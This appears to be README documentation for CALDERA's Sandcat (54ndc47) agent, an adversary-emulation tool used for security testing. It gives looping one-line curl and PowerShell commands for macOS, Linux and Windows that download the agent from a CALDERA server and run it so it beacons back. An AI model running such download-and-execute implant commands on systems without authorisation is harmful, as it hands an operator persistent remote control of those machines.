The Sandcat plugin, otherwise known as 54ndc47, is the default agent that CALDERA ships with. 54ndc47 is currently written in GoLang for cross-platform compatibility. 

54ndc47 agents require network connectivity to CALDERA at port 8888.

## Deploy 

To deploy 54ndc47, use one of the built-in delivery commands which allows you to run the agent on any operating system. Each of these commands downloads the compiled 54ndc47 executable from CALDERA and runs it immediately:

**OSX**:
```
while true; do curl -sk -X POST -H 'file:sandcat-darwin' http://localhost:8888/file/download > /tmp/sandcat-darwin && chmod +x /tmp/sandcat-darwin && /tmp/sandcat-darwin http://localhost:8888 my_group; sleep 60; done
```

**Linux**:
```
while true; do curl -sk -X POST -H 'file:sandcat-linux' http://localhost:8888/file/download > /tmp/sandcat-linux && chmod +x /tmp/sandcat-linux && /tmp/sandcat-linux http://localhost:8888 my_group; sleep 60; done
```

**Windows**:
```
while($true) {$url="http://localhost:8888/file/download";$wc=New-Object System.Net.WebClient;$wc.Headers.add("file","sandcat.exe");$output="C:\Users\Public\sandcat.exe";$wc.DownloadFile($url,$output);C:\Users\Public\sandcat.exe http://localhost:8888 my_group; sleep 60}
```


_Note: the IP address will need to be updated from localhost to the IP/FQDN where CALDERA is hosted._

Once the agent is running, it should show log messages when it beacons into CALDERA.